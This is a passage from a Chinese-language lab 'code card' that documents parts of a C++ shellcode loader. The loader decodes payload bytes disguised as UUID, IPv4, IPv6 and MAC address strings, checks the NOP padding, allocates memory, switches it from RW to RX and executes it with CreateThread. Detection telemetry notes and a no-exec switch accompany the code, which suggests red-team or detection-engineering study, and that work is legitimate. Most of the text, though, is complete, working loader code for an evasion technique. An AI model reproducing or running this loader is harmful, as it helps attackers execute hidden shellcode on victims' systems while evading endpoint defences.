// decodeUuidLine：用 UuidFromStringA 把 36 字符 UUID 文本直接写入 16 字节输出。
// 输入一行文本与 16 字节缓冲；成功返回 true，失败填 err（含 RPC_S_INVALID_UUID 数值）。
bool decodeUuidLine(const std::string& s, uint8_t* out, std::string& err) {
    // 编码侧固定输出 8-4-4-4-12 形式，长度不符先于 API 调用拒绝
    if (s.size() != 36) { err = "UUID line length != 36"; return false; }
    UUID uuid{};
    // UuidFromStringA 的第二个参数就是目标内存，直接写入；不需要 RpcStringFreeA
    RPC_STATUS st = UuidFromStringA(reinterpret_cast<RPC_CSTR>(
        const_cast<char*>(s.c_str())), &uuid);
    if (st != RPC_S_OK) {
        // RPC_S_INVALID_UUID 为 1769 (0x6E9)；其余 RPC 状态同样按校验失败处理
        err = "UuidFromStringA failed with RPC_S_INVALID_UUID (" + std::to_string(st) + ")";
        return false;
    }
    // UUID 结构体为 16 字节网络布局，与 uuid.UUID(bytes=chunk) 的输入顺序一致
    std::memcpy(out, &uuid, 16);
    return true;
}

// parseIpv4Fallback：自写严格点分十进制解析（等价 inet_pton(AF_INET)），输出 4 字节。
// 拒绝前导零、空段、非数字与越界数字；成功写入 out[0..3] 网络序。
bool parseIpv4Fallback(const std::string& s, uint8_t out[4]) {
    size_t pos = 0;
    for (int i = 0; i < 4; ++i) {
        if (i && (pos >= s.size() || s[pos] != '.')) return false;
        if (i) ++pos;
        // 每段 1–3 位，单字符 0 合法，多位不得前导零
        size_t start = pos;
        int val = 0;
        while (pos < s.size() && s[pos] >= '0' && s[pos] <= '9') {
            val = val * 10 + (s[pos++] - '0');
            if (val > 255) return false;
        }
        if (pos == start || (pos - start > 1 && s[start] == '0')) return false;
        out[i] = static_cast<uint8_t>(val);
    }
    return pos == s.size();  // 拒绝尾随字符
}

// decodeIpv4Line：优先调用 ntdll!RtlIpv4StringToAddressA，否则回退自写解析。
// 输入一行文本与 4 字节输出；成功返回 true，失败填 err。
bool decodeIpv4Line(const std::string& s, uint8_t* out, std::string& err) {
    if (g_apis.ipv4) {
        in_addr addr{};
        PCSTR term = nullptr;
        // Strict=TRUE 要求四段完整十进制；NTSTATUS 0 为 STATUS_SUCCESS
        LONG st = g_apis.ipv4(s.c_str(), TRUE, &term, &addr);
        if (st != 0 || !term || *term != '\0') {
            err = "RtlIpv4StringToAddressA failed (STATUS=" + std::to_string(st) + ")";
            return false;
        }
        // in_addr.S_un.S_addr 为网络序 4 字节，直接 memcpy 到目标偏移
        std::memcpy(out, &addr, 4);
        return true;
    }
    if (!parseIpv4Fallback(s, out)) { err = "IPv4 fallback parser rejected text"; return false; }
    return true;
}
```
条件：见卡头前提；需 `rpcrt4.lib` 提供 `UuidFromStringA`，`ntdll.dll` 导出不可用时 IPv4 自动回退自写解析。
检测/噪声：动态解析 ntdll 导出可在用户态 API 遥测与调用栈中出现 `GetProcAddress`/`RtlIpv4StringToAddressA`；`UuidFromStringA` 来自 `rpcrt4.dll` 导入或动态调用。

### 13. 解码侧：IPv6 压缩形式与 MAC 六字节还原

本段实现 IPv6 与 MAC 行解码。IPv6 优先用 `RtlIpv6StringToAddressA`，回退自写解析器支持 `::` 压缩及末段 IPv4 嵌入，始终输出 16 字节；MAC 严格解析 `aa:bb:cc:dd:ee:ff` 形态并输出 6 字节。

```cpp
// decode_addresses.cpp 第 7/11 段：IPv6（含 :: 压缩）与 MAC 六字节行解码
// splitHexGroups：把 IPv6 的一侧拆为 16 位组；允许末组为点分 IPv4 并展开为两组。
// 输入一侧文本与输出向量；任一空组、超长组或非法字符返回 false。
bool splitHexGroups(const std::string& part, std::vector<uint16_t>& out) {
    if (part.empty()) return false;  // 空侧只能由调用方在 :: 分支处理
    size_t pos = 0;
    while (pos < part.size()) {
        size_t colon = part.find(':', pos);
        std::string tok = (colon == std::string::npos) ? part.substr(pos)
                                                       : part.substr(pos, colon - pos);
        if (tok.empty()) return false;  // 连续冒号或首尾单冒号非法
        // 末项含 '.' 时按嵌入 IPv4 处理，占 2 个 16 位组
        if (tok.find('.') != std::string::npos) {
            if (colon != std::string::npos) return false;  // IPv4 必须是最后一段
            uint8_t v4[4];
            if (!parseIpv4Fallback(tok, v4)) return false;
            out.push_back(static_cast<uint16_t>((v4[0] << 8) | v4[1]));
            out.push_back(static_cast<uint16_t>((v4[2] << 8) | v4[3]));
            return true;
        }
        if (tok.size() > 4) return false;  // 每组最多 4 位十六进制
        uint16_t val = 0;
        for (char c : tok) {
            int h = hexVal(c);
            if (h < 0) return false;
            val = static_cast<uint16_t>((val << 4) | h);
        }
        out.push_back(val);
        if (colon == std::string::npos) return true;
        pos = colon + 1;
    }
    return false;
}

// parseIpv6Fallback：自写 inet_pton(AF_INET6) 等价解析器，支持 :: 压缩形式。
// 无论输入是否压缩，输出恒为 16 字节；长度不等即拒绝，避免破坏后续块对齐。
bool parseIpv6Fallback(const std::string& s, uint8_t out[16]) {
    size_t dc = s.find("::");
    if (dc != std::string::npos && s.find("::", dc + 2) != std::string::npos) return false;
    std::vector<uint16_t> head, tail;
    if (dc == std::string::npos) {
        if (!splitHexGroups(s, head)) return false;
    } else {
        // 压缩形式允许一侧为空（如 ::1 或 2001:db8::），但不能两侧都空
        std::string left = s.substr(0, dc), right = s.substr(dc + 2);
        if (!left.empty() && !splitHexGroups(left, head)) return false;
        if (!right.empty() && !splitHexGroups(right, tail)) return false;
        if (head.empty() && tail.empty()) return false;
    }
    size_t total = head.size() + tail.size();
    // 无压缩时须恰好 8 组；有压缩时须少于 8 组，至少补 1 个零组
    if (dc == std::string::npos ? (total != 8) : (total >= 8)) return false;
    size_t idx = 0;
    for (uint16_t g : head) {
        out[idx++] = static_cast<uint8_t>(g >> 8);  // 高字节在前（网络序）
        out[idx++] = static_cast<uint8_t>(g & 0xFF);
    }
    // 中间补 (8 - total) 个全零 16 位组，这是 :: 的语义
    for (size_t z = total; z < 8; ++z) { out[idx++] = 0; out[idx++] = 0; }
    for (uint16_t g : tail) {
        out[idx++] = static_cast<uint8_t>(g >> 8);
        out[idx++] = static_cast<uint8_t>(g & 0xFF);
    }
    return idx == 16;  // 长度断言：必须恰好填满 16 字节
}

// decodeIpv6Line：优先调用 ntdll!RtlIpv6StringToAddressA，否则回退自写解析。
// 输入一行文本与 16 字节输出；成功返回 true，失败填 err。
bool decodeIpv6Line(const std::string& s, uint8_t* out, std::string& err) {
    if (g_apis.ipv6) {
        in6_addr addr{};
        PCSTR term = nullptr;
        // RtlIpv6StringToAddressA 只有 3 个参数，无 Strict 参数
        LONG st = g_apis.ipv6(s.c_str(), &term, &addr);
        if (st != 0 || !term || *term != '\0') {
            err = "RtlIpv6StringToAddressA failed (STATUS=" + std::to_string(st) + ")";
            return false;
        }
        // in6_addr 恒为 16 字节，与 16 字节块一一对应
        std::memcpy(out, &addr, 16);
        return true;
    }
    if (!parseIpv6Fallback(s, out)) {
        err = "IPv6 fallback parser rejected compressed or malformed text";
        return false;
    }
    return true;
}

// parseMacStrict：严格解析 17 字符 aa:bb:cc:dd:ee:ff，输出 6 字节。
bool parseMacStrict(const std::string& s, uint8_t out[6]) {
    if (s.size() != 17) return false;
    for (int i = 0; i < 6; ++i) {
        // 第 1 组之外，每组前必须有单个冒号分隔符
        if (i > 0 && s[i * 3 - 1] != ':') return false;
        int hi = hexVal(s[i * 3]), lo = hexVal(s[i * 3 + 1]);
        if (hi < 0 || lo < 0) return false;
        out[i] = static_cast<uint8_t>((hi << 4) | lo);
    }
    return true;
}

// decodeMacLine：MAC 行的统一入口，写入 6 字节缓冲。
bool decodeMacLine(const std::string& s, uint8_t* out, std::string& err) {
    if (!parseMacStrict(s, out)) { err = "MAC text must be 6 colon-separated hex octets"; return false; }
    return true;
}
```
条件：见卡头前提；IPv6 压缩形式 `::1` 还原为 16 字节，若自写解析器按冒号计数会得到长度不等的结果并触发 `E_VERIFY`。
检测/噪声：无独立行为，随按行解码触发；`RtlIpv6StringToAddressA` 动态解析可在用户态 API 遥测中出现，MAC 解析无系统 API。

### 14. 解码侧：头部解析、文件读取与按行还原

本段读取 `<ENCODED_TXT>`，校验首行元信息与模式、条数、补齐长度是否自洽，再按行调用对应解码原语写入 `HeapAlloc` 缓冲。`HeapGuard` 保证任何异常路径都会释放堆缓冲。

```cpp
// decode_addresses.cpp 第 8/11 段：头部解析、文件读取与按行还原到 HeapAlloc
// LineDecoder：统一行解码函数签名，输入一行文本与定长块输出缓冲。
using LineDecoder = bool (*)(const std::string&, uint8_t*, std::string&);

// HeapGuard：拥有 GetProcessHeap 分配的缓冲，析构时释放，覆盖异常路径。
struct HeapGuard {
    uint8_t* ptr = nullptr;
    explicit HeapGuard(uint8_t* p) : ptr(p) {}
    ~HeapGuard() { if (ptr) HeapFree(GetProcessHeap(), 0, ptr); }
    HeapGuard(const HeapGuard&) = delete;
    HeapGuard& operator=(const HeapGuard&) = delete;
    uint8_t* release() { uint8_t* p = ptr; ptr = nullptr; return p; }
};

// selectDecoder：按模式名返回行解码函数；未知模式返回 nullptr。
LineDecoder selectDecoder(const std::string& mode) {
    if (mode == "uuid") return decodeUuidLine;
    if (mode == "ipv4") return decodeIpv4Line;
    if (mode == "ipv6") return decodeIpv6Line;
    if (mode == "mac") return decodeMacLine;
    return nullptr;
}

// parseDecimal：严格解析无符号十进制字符串，拒绝空串、符号与非数字。
bool parseDecimal(const std::string& s, size_t& out) {
    if (s.empty()) return false;
    size_t v = 0;
    for (char c : s) {
        if (c < '0' || c > '9') return false;
        v = v * 10 + static_cast<size_t>(c - '0');
        if (v > MAX_ENCODED_BYTES) return false;  // 防止长度字段溢出
    }
    out = v;
    return true;
}

// parseHeader：解析首行 # mode=... orig=... padded=... count=... sha256=...
// 输入首行文本，输出 FileHeader；字段顺序、数量或格式不符返回 false。
bool parseHeader(const std::string& line, FileHeader& h) {
    std::istringstream iss(line);
    std::string tag, mf, of, pf, cf, sf, extra;
    if (!(iss >> tag >> mf >> of >> pf >> cf >> sf)) return false;
    if (iss >> extra) return false;  // 拒绝尾随字段
    if (tag != "#" || mf.rfind("mode=", 0) != 0 || of.rfind("orig=", 0) != 0 ||
        pf.rfind("padded=", 0) != 0 || cf.rfind("count=", 0) != 0 ||
        sf.rfind("sha256=", 0) != 0) return false;
    h.mode = mf.substr(5);
    if (blockSizeOf(h.mode) == 0) return false;
    if (!parseDecimal(of.substr(5), h.orig) ||
        !parseDecimal(pf.substr(7), h.padded) ||
        !parseDecimal(cf.substr(6), h.count)) return false;
    h.sha256Prefix = sf.substr(7);
    if (h.sha256Prefix.size() != 8) return false;
    for (char c : h.sha256Prefix) {
        if (hexVal(c) < 0 || (c >= 'A' && c <= 'F')) return false;  // 仅小写十六进制
    }
    return true;
}

// readEncodedFile：读取 <ENCODED_TXT> 并校验头部与逐行形态，返回数据行向量。
// 文件不存在按 E_NOT_FOUND(1)，读取被拒按 E_PERM(4)，格式/长度不自洽按 E_VERIFY(3)。
std::vector<std::string> readEncodedFile(const std::string& path, FileHeader& h) {
    DWORD attr = GetFileAttributesA(path.c_str());
    if (attr == INVALID_FILE_ATTRIBUTES) {
        DWORD err = GetLastError();
        if (err == ERROR_FILE_NOT_FOUND || err == ERROR_PATH_NOT_FOUND)
            throw CardError(EXIT_ARG, "E_NOT_FOUND", "encoded array file not found");
        throw CardError(EXIT_PERM, "E_PERM", "encoded array file access denied");
    }
    std::ifstream fin(path, std::ios::binary);
    if (!fin) throw CardError(EXIT_PERM, "E_PERM", "encoded array file open denied");
    std::vector<std::string> lines;
    std::string line;
    bool headerSeen = false;
    // 逐行读取；跳过空行，首条非空行必须是头部注释，其余行不得为注释
    while (std::getline(fin, line)) {
        if (!line.empty() && line.back() == '\r') line.pop_back();  // 兼容 CRLF
        if (line.empty()) continue;
        if (!headerSeen) {
            if (!parseHeader(line, h)) throw CardError(EXIT_VERIFY, "E_VERIFY",
                                                      "invalid encoded file header");
            headerSeen = true;
            continue;
        }
        if (line[0] == '#') throw CardError(EXIT_VERIFY, "E_VERIFY",
                                           "unexpected comment line after header");
        lines.push_back(line);
        if (lines.size() > MAX_LINES) throw CardError(EXIT_VERIFY, "E_FRAME",
                                                     "too many encoded lines");
    }
    if (!headerSeen) throw CardError(EXIT_VERIFY, "E_VERIFY", "missing encoded file header");
    // 头部字段必须与块长、补齐规则和总行数自洽，防止错位解码
    size_t block = blockSizeOf(h.mode);
    size_t expectedPadded = ((h.orig + block - 1) / block) * block;
    if (h.orig == 0 || h.padded != expectedPadded || h.padded > MAX_SHELLCODE_BYTES ||
        h.count != lines.size() || h.count != h.padded / block) {
        throw CardError(EXIT_VERIFY, "E_FRAME", "header length/count mismatch");
    }
    emitLog(20, "encoded.read", EXIT_OK,
            "encoded array loaded: mode=" + h.mode + " lines=" + std::to_string(h.count),
            nullptr, static_cast<long long>(h.padded));
    return lines;
}

// decodeAll：按行解码到 HeapAlloc 缓冲；返回堆指针（异常时由 HeapGuard 自动释放）。
// 输入头部、数据行与显式模式；任一行解析失败抛 E_VERIFY(3) 并附行号与 API 原因。
uint8_t* decodeAll(const FileHeader& h, const std::vector<std::string>& lines,
                   const std::string& mode) {
    LineDecoder decoder = selectDecoder(mode);
    if (!decoder) throw CardError(EXIT_ARG, "E_ARG", "no decoder for mode");
    // HEAP_ZERO_MEMORY 使未填充区域为 0，便于在失败时观察而非读到未初始化字节
    uint8_t* buf = static_cast<uint8_t*>(
        HeapAlloc(GetProcessHeap(), HEAP_ZERO_MEMORY, h.padded));
    if (!buf) throw CardError(EXIT_PERM, "E_PERM", "HeapAlloc failed");
    HeapGuard guard(buf);
    size_t block = blockSizeOf(mode);
    for (size_t i = 0; i < lines.size(); ++i) {
        std::string err;
        // 每条文本还原到 buf + i*block，偏移由块长决定，保证与编码侧切片一致
        if (!decoder(lines[i], buf + i * block, err)) {
            throw CardError(EXIT_VERIFY, "E_VERIFY",
                            "line " + std::to_string(i + 1) + ": " + err);
        }
        // DEBUG 级别逐条记录长度，不记录编码文本或还原字节
        emitLog(10, "chunk.decoded", EXIT_OK, "one encoded line restored", nullptr,
                static_cast<long long>(block));
    }
    return guard.release();  // 所有权转交调用方，调用方须用 HeapGuard 接管
}
```
条件：见卡头前提；`<ENCODED_TXT>` 首行必须是合法 `#` 头部，模式与 `--mode` 须一致；`HeapAlloc` 失败按 `E_PERM` 退出 4。
检测/噪声：读取 `<ENCODED_TXT>` 可触发 Sysmon 11（FileRead，取决于配置）；逐行 `UuidFromStringA`/`RtlIpv4StringToAddressA`/`RtlIpv6StringToAddressA` 调用序列构成解码侧 API 遥测。

### 15. 解码侧：填充核对、页保护翻转与线程执行

本段校验 `[orig, padded)` 全为 `0x90`，默认把执行长度裁回 `orig`，再把堆缓冲复制到 `VirtualAlloc` 私有 RW 页、`VirtualProtect` 转 RX 并 `CreateThread` 等待结束。`--no-exec` 与 `--keep-padding` 用于隔离靶场对比。

```cpp
// decode_addresses.cpp 第 9/11 段：填充核对、RW->RX 页保护翻转与线程创建
// verifyPadding：核对补齐区间全为 0x90；任一字节不符抛 E_VERIFY(3)。
// 该校验保证解码侧知道原始长度与补位边界，避免把非 NOP 尾部误当作载荷。
void verifyPadding(const uint8_t* buf, size_t orig, size_t padded) {
    for (size_t i = orig; i < padded; ++i) {
        if (buf[i] != 0x90) {
            throw CardError(EXIT_VERIFY, "E_VERIFY",
                            "padding byte at offset " + std::to_string(i) + " is not 0x90");
        }
    }
    emitLog(20, "padding.verified", EXIT_OK,
            "trailing NOP padding checked: count=" + std::to_string(padded - orig));
}

// executeDecoded：分配私有 RW 页、复制还原字节、转 RX 并创建线程等待退出。
// 输入堆缓冲与执行长度；noExec=true 时只记 decode.verified 直接返回，不分配可执行页。
void executeDecoded(const uint8_t* heap, size_t execLen, bool noExec) {
    if (noExec || execLen == 0) {
        // 教学开关：只验证解码与填充，不触发页保护翻转与线程创建
        emitLog(20, "decode.verified", EXIT_OK, "decode verified; execution skipped",
                nullptr, static_cast<long long>(execLen));
        return;
    }
    // 分配 MEM_PRIVATE|MEM_COMMIT 页，初始 RW；本卡不跨进程写内存
    uint8_t* exec = static_cast<uint8_t*>(
        VirtualAlloc(nullptr, execLen, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE));
    if (!exec) throw CardError(EXIT_PERM, "E_PERM", "VirtualAlloc(RW) failed");
    std::memcpy(exec, heap, execLen);  // RW 期间完成全部写入
    DWORD old = 0;
    // 写入完成后转 PAGE_EXECUTE_READ；若被策略拦截则释放页并按 E_PERM 退出
    if (!VirtualProtect(exec, execLen, PAGE_EXECUTE_READ, &old)) {
        VirtualFree(exec, 0, MEM_RELEASE);
        throw CardError(EXIT_PERM, "E_PERM", "VirtualProtect(RW->RX) denied");
    }
    emitLog(20, "page.protected", EXIT_OK, "private page RW->RX before thread creation",
            nullptr, static_cast<long long>(execLen));
    // 在当前进程创建线程执行；跨进程变体才会触发 Sysmon 8 CreateRemoteThread
    HANDLE hThread = CreateThread(nullptr, 0,
        reinterpret_cast<LPTHREAD_START_ROUTINE>(exec), nullptr, 0, nullptr);
    if (!hThread) {
        VirtualFree(exec, 0, MEM_RELEASE);
        throw CardError(EXIT_PERM, "E_PERM", "CreateThread failed");
    }
    emitLog(20, "thread.created", EXIT_OK, "thread created at restored code buffer");
    DWORD wait = WaitForSingleObject(hThread, WAIT_THREAD_MS);
    if (wait == WAIT_TIMEOUT) {
        // 线程仍在运行时不得释放其代码页，关闭句柄后直接退出并记 E_TIMEOUT(2)
        CloseHandle(hThread);
        throw CardError(EXIT_INTERNAL, "E_TIMEOUT", "created thread did not finish in time");
    }
    if (wait != WAIT_OBJECT_0) {
        // 等待异常同样保留代码页，避免释放后残留线程取指
        CloseHandle(hThread);
        throw CardError(EXIT_INTERNAL, "E_TIMEOUT", "WaitForSingleObject failed");
    }
    DWORD threadCode = 0;
    GetExitCodeThread(hThread, &threadCode);  // 只记线程退出码，不记载荷内容
    emitLog(20, "thread.finished", EXIT_OK,
            "thread finished: exit_code=" + std::to_string(threadCode));
    CloseHandle(hThread);
    VirtualFree(exec, 0, MEM_RELEASE);  // 线程已退出，释放自建可执行私有页
}
```
条件：见卡头前提；默认执行长度裁回 `orig`，`--keep-padding` 会保留尾部 `\x90` 并可能改变入口定位；`--no-exec` 不分配可执行页。
检测/噪声：`VirtualAlloc(RW)` → `VirtualProtect(RX)` → `CreateThread` 序列与 ETW-TI `NtAllocateVirtualMemory`/`NtProtectVirtualMemory`、Sysmon 1/8（本进程为 Sysmon 1，跨进程变体为 Sysmon 8）对应；`--no-exec` 与 `--selftest` 无此行为。

### 16. 解码侧：离线往返自检

本段提供 `--selftest`：用确定性测试字节模式在内存中完成「C++ 编码 → C++ 解码 → 逐字节比对」，并断言非法 UUID 触发 `RPC_S_INVALID_UUID`、压缩 IPv6 `::1` 还原为 16 字节。全程不写文件、不分配可执行页、不创建线程。

```cpp
// decode_addresses.cpp 第 10/11 段：离线往返自检（编码-解码-断言）
// encodeChunkForSelftest：仅用于自检的 C++ 侧编码，把定长块转为对应模式文本。
// 输入块指针与模式名，输出一行文本；失败抛 CardError(3, "E_VERIFY")。
std::string encodeChunkForSelftest(const uint8_t* chunk, const std::string& mode) {
    if (mode == "uuid") {
        // UuidToStringA 会分配 RPC 字符串，因此只有这个方向需要 RpcStringFreeA
        UUID u{};
        std::memcpy(&u, chunk, 16);
        RPC_CSTR text = nullptr;
        if (UuidToStringA(&u, &text) != RPC_S_OK || !text)
            throw CardError(EXIT_VERIFY, "E_VERIFY", "UuidToStringA failed in selftest");
        std::string out(reinterpret_cast<char*>(text));
        RpcStringFreeA(&text);  // 释放 UuidToStringA 的分配，UuidFromStringA 不需要此调用
        return out;
    }
    if (mode == "ipv4") {
        // inet_ntoa 返回静态缓冲，立即拷贝为 std::string
        in_addr a{};
        std::memcpy(&a, chunk, 4);
        return std::string(inet_ntoa(a));
    }
    if (mode == "ipv6") {
        // inet_ntop 输出可能含 :: 压缩形式，长度不定但还原恒为 16 字节
        in6_addr a{};
        std::memcpy(&a, chunk, 16);
        char buf[INET6_ADDRSTRLEN]{};
        if (!inet_ntop(AF_INET6, &a, buf, sizeof(buf)))
            throw CardError(EXIT_VERIFY, "E_VERIFY", "inet_ntop failed in selftest");
        return std::string(buf);
    }
    // MAC 逐字节格式化为两位小写十六进制并以冒号连接
    char buf[18]{};
    std::snprintf(buf, sizeof(buf), "%02x:%02x:%02x:%02x:%02x:%02x",
                  chunk[0], chunk[1], chunk[2], chunk[3], chunk[4], chunk[5]);
    return buf;
}

// runSelftest：在内存中验证四种模式、多种长度与两个失败分支；无文件与页保护副作用。
void runSelftest() {
    // 仅初始化 Winsock 文本转换函数，不创建套接字、不产生网络流量
    WSADATA wsa{};
    if (WSAStartup(MAKEWORD(2, 2), &wsa) != 0)
        throw CardError(EXIT_INTERNAL, "E_INTERNAL", "WSAStartup failed in selftest");
    std::vector<uint8_t> pattern(256);
    for (size_t i = 0; i < pattern.size(); ++i)
        pattern[i] = static_cast<uint8_t>(i);  // 覆盖 0x00..0xff 全字节值
    const size_t cases[] = {1, 3, 4, 5, 6, 15, 16, 17, 63, 256};
    const char* const modes[] = {"uuid", "ipv4", "ipv6", "mac"};
    int roundtrips = 0;
    for (const char* mode : modes) {
        size_t block = blockSizeOf(mode);
        LineDecoder decoder = selectDecoder(mode);
        for (size_t size : cases) {
            // 从不同起点截取，避免所有模式都落在同一种对齐边界
            size_t start = (size * 7) % 256;
            std::vector<uint8_t> data(pattern.begin() + start, pattern.begin() + start + size);
            size_t padded = ((size + block - 1) / block) * block;
            std::vector<uint8_t> expect = data;
            expect.resize(padded, 0x90);  // 补齐区间必须全为 NOP
            std::vector<uint8_t> rebuilt(padded, 0);
            for (size_t off = 0; off < padded; off += block) {
                std::string text = encodeChunkForSelftest(expect.data() + off, mode);
                std::string err;
                if (!decoder(text, rebuilt.data() + off, err))
                    throw CardError(EXIT_VERIFY, "E_VERIFY",
                                    std::string("selftest decode failed: ") + err);
            }
            // 逐字节比对补齐后缓冲与裁剪回原始长度的结果
            if (rebuilt != expect)
                throw CardError(EXIT_VERIFY, "E_VERIFY", "selftest round-trip mismatch");
            verifyPadding(rebuilt.data(), size, padded);
            ++roundtrips;
        }
    }
    // 失败断言 1：非法 UUID 文本必须返回 RPC_S_INVALID_UUID (1769)
    uint8_t tmp[16]{};
    std::string err;
    if (decodeUuidLine("zzzzzzzz-0000-0000-0000-000000000000", tmp, err) ||
        err.find("1769") == std::string::npos)
        throw CardError(EXIT_VERIFY, "E_VERIFY", "selftest: RPC_S_INVALID_UUID assertion failed");
    // 失败断言 2：压缩 IPv6 ::1 必须还原为 15 个零字节加末字节 0x01
    if (!decodeIpv6Line("::1", tmp, err) || tmp[15] != 0x01)
        throw CardError(EXIT_VERIFY, "E_VERIFY", "selftest: compressed IPv6 assertion failed");
    for (int i = 0; i < 15; ++i) {
        if (tmp[i] != 0)
            throw CardError(EXIT_VERIFY, "E_VERIFY", "selftest: compressed IPv6 zero fill failed");
    }
    WSACleanup();
    std::printf("decoder self-test ok: modes=4 cases=10 roundtrips=%d "
                "invalid_uuid=1769 compressed_ipv6=16 no_exec_no_thread=1\n", roundtrips);
}
```
条件：见卡头前提；`--selftest` 直接调用 `WSAStartup` 做本地文本转换，不建立连接、不写 `<ENCODED_TXT>`。
检测/噪声：`WSAStartup`/`WSACleanup` 属进程内本地初始化，不产生出站包；无 Sysmon 8、无 `VirtualProtect(RW->RX)` 与 `CreateThread`。

### 17. 解码侧：主流程编排与异常兜底

本段串联配置加载、ntdll 解析、文件读取、逐行还原、填充核对与执行；`HeapGuard` 覆盖从 `HeapAlloc` 到 `executeDecoded` 返回之间的全部路径。`main` 统一输出 `fatal` 并返回 D02 退出码 0–4。

```cpp
// decode_addresses.cpp 第 11/11 段：run 编排与 main 异常兜底
// run：按调用链顺序完成解码与可选执行；返回 D02 退出码 0，失败抛 CardError。
int run(int argc, char** argv) {
    // --help 在最前短路，不读取配置、不解析 ntdll、不产生日志
    Options o = parseArgs(argc, argv);
    if (o.help) { usage(); return EXIT_OK; }
    RuntimeConfig cfg = loadRuntimeConfig(o);
    resolveNtdllApis();
    // --selftest 只做内存往返与两条失败断言，不读取 <ENCODED_TXT>
    if (o.selftest) { runSelftest(); return EXIT_OK; }
    FileHeader h;
    std::vector<std::string> lines = readEncodedFile(cfg.encodedTxt, h);
    // auto 使用头部模式；显式 --mode 必须与头部一致，防止错用块长解码
    std::string mode = (cfg.mode == "auto") ? h.mode : cfg.mode;
    if (mode != h.mode)
        throw CardError(EXIT_VERIFY, "E_VERIFY", "explicit mode conflicts with file header");
    uint8_t* heap = decodeAll(h, lines, mode);
    HeapGuard guard(heap);  // 接管所有权，覆盖 verifyPadding 与 executeDecoded 的异常路径
    verifyPadding(heap, h.orig, h.padded);
    // 默认裁回 orig 执行；--keep-padding 保留尾部 NOP 用于观察定位偏差
    size_t execLen = o.keepPadding ? h.padded : h.orig;
    emitLog(20, "decode.ok", EXIT_OK,
            "all lines restored: mode=" + mode + " exec_len=" + std::to_string(execLen) +
            " keep_padding=" + (o.keepPadding ? "1" : "0"),
            nullptr, static_cast<long long>(execLen));
    executeDecoded(heap, execLen, o.noExec);
    return EXIT_OK;  // guard 在此析构释放 HeapAlloc 缓冲
}

}  // namespace

// main：程序入口；受控错误原样透传 code/shortCode，标准与未知异常归 E_INTERNAL(2)。
int main(int argc, char** argv) {
    try {
        return run(argc, argv);
    } catch (const CardError& e) {
        // 受控失败：写 fatal JSONL 与 stderr 短码，返回 1/2/3/4
        emitLog(40, "fatal", e.code, "aborted",
                (std::string(e.shortCode) + ": " + e.what()).c_str());
        std::fprintf(stderr, "decode failed [%s]: %s\n", e.shortCode.c_str(), e.what());
        return e.code;
    } catch (const std::exception& e) {
        // 未预期标准异常只记类型名，避免消息含本机路径或载荷片段
        emitLog(40, "fatal", EXIT_INTERNAL, "aborted: unexpected exception",
                (std::string("E_INTERNAL: ") + typeid(e).name()).c_str());
        return EXIT_INTERNAL;
    } catch (...) {
        // 未知异常兜底，返回 2
        emitLog(40, "fatal", EXIT_INTERNAL, "aborted: unknown exception", "E_INTERNAL");
        return EXIT_INTERNAL;
    }
}
```
条件：见卡头前提；`--no-exec` 与 `--selftest` 不调用 `VirtualProtect`/`CreateThread`；显式 `--mode` 与头部不符按 `E_VERIFY` 退出 3。
检测/噪声：成功正常路径产生 `decode.ok`、`page.protected`、`thread.created`、`thread.finished`；`fatal` 行含 `rc` 0–4 与 `E_*` 短码，不含编码文本行或载荷字节。

## 预期行为与失败分支

| 情况 | 程序行为 | 退出码 | 短码/日志 |
| --- | --- | --- | --- |
| `--help`（两侧） | 打印用法，不读配置、不解码、不执行 | 0 | `E_OK` |
| `encode_addresses.py --selftest` | 4 模式 × 10 种长度的内存往返与 5 例非法 JSON 拒绝，删除自检临时文件 | 0 | `E_OK`（`encoder self-test ok`） |
| `decode_addresses.exe --selftest` | 4 模式 × 10 种长度的 C++ 编码/解码比对，断言 `RPC_S_INVALID_UUID` 与 `::1` 16 字节还原 | 0 | `E_OK`（`decoder self-test ok`） |
| 正常编码与解码执行 | Python 写出头部 + 字符串数组 → C++ 还原到 `HeapAlloc` → 校验 NOP 补齐 → 裁回 `orig` → `VirtualAlloc(RW)` → `VirtualProtect(RX)` → `CreateThread` 等待结束并释放页与堆 | 0 | `E_OK`（`encoded.written`/`decode.ok`/`page.protected`/`thread.created`/`thread.finished`） |
| `--no-exec` | 完成文件读取、逐行解码、填充核对与 `decode.ok`，不分配可执行页、不创建线程 | 0 | `E_OK`（`decode.verified`） |
| `--keep-padding` | 执行长度取 `padded`，尾部 `\x90` 留在执行缓冲末尾，可能使入口/结尾定位偏移 | 0 | `E_OK`（`decode.ok` 中 `keep_padding=1`） |
| UUID 文本非法（如 `zzzzzzzz-...`） | `UuidFromStringA` 返回 `RPC_S_INVALID_UUID`（1769，0x6E9），附行号终止，释放 `HeapAlloc` | 3 | `E_VERIFY`（`fatal`） |
| IPv6 文本含 `::` 压缩形式 | `RtlIpv6StringToAddressA` 或自写解析器均还原为 16 字节；旧式按冒号切 8 组的实现会得到长度不等并破坏块对齐 | 0 或 3 | `E_OK`；错误实现为 `E_VERIFY` |
| 补齐字节非 `0x90` 或 `orig`/`padded`/`count` 与块长不自洽 | 执行前拒绝，不创建 RW/RX 页与线程 | 3 | `E_VERIFY` / `E_FRAME`（`fatal`） |
| `<ENCODED_TXT>` 缺失、显式 `--config` 不存在或路径含 `..` 越界 | 不进入解码；按错误类别返回参数或权限码 | 1 或 4 | `E_NOT_FOUND` / `E_ARG` / `E_PERM` |
| JSON 语法错误、BOM、非 UTF-8、重复键、顶层非对象、字段类型不符 | 拒绝配置层；不进入编码或解码 | 3 | `E_JSON` / `E_VERIFY` |
| `HeapAlloc`、`VirtualAlloc`、`VirtualProtect` 或 `CreateThread` 被拒 | 释放已分配资源后返回权限错误；CFG/ACG 等策略下的预期失败面 | 4 | `E_PERM`（`fatal`） |
| 自建线程超时未退出 | 关闭线程句柄但**不释放**其代码页，记超时后退出 | 2 | `E_TIMEOUT`（`fatal`） |
| 未预期异常 | 两侧入口兜底，仅记异常类型名 | 2 | `E_INTERNAL`（`fatal`） |

## 对应检测观测

以下观测点依据清单行的检测要求、[公共约定](../../../../../项目文档/代码卡组装/公共约定.md) 与 [Sysmon 日志采集 README](../../../../检测响应/Sysmon日志采集/README.md) 整理；本卡为文档核对，未实机采集事件，规则名与阈值写卡时回填。

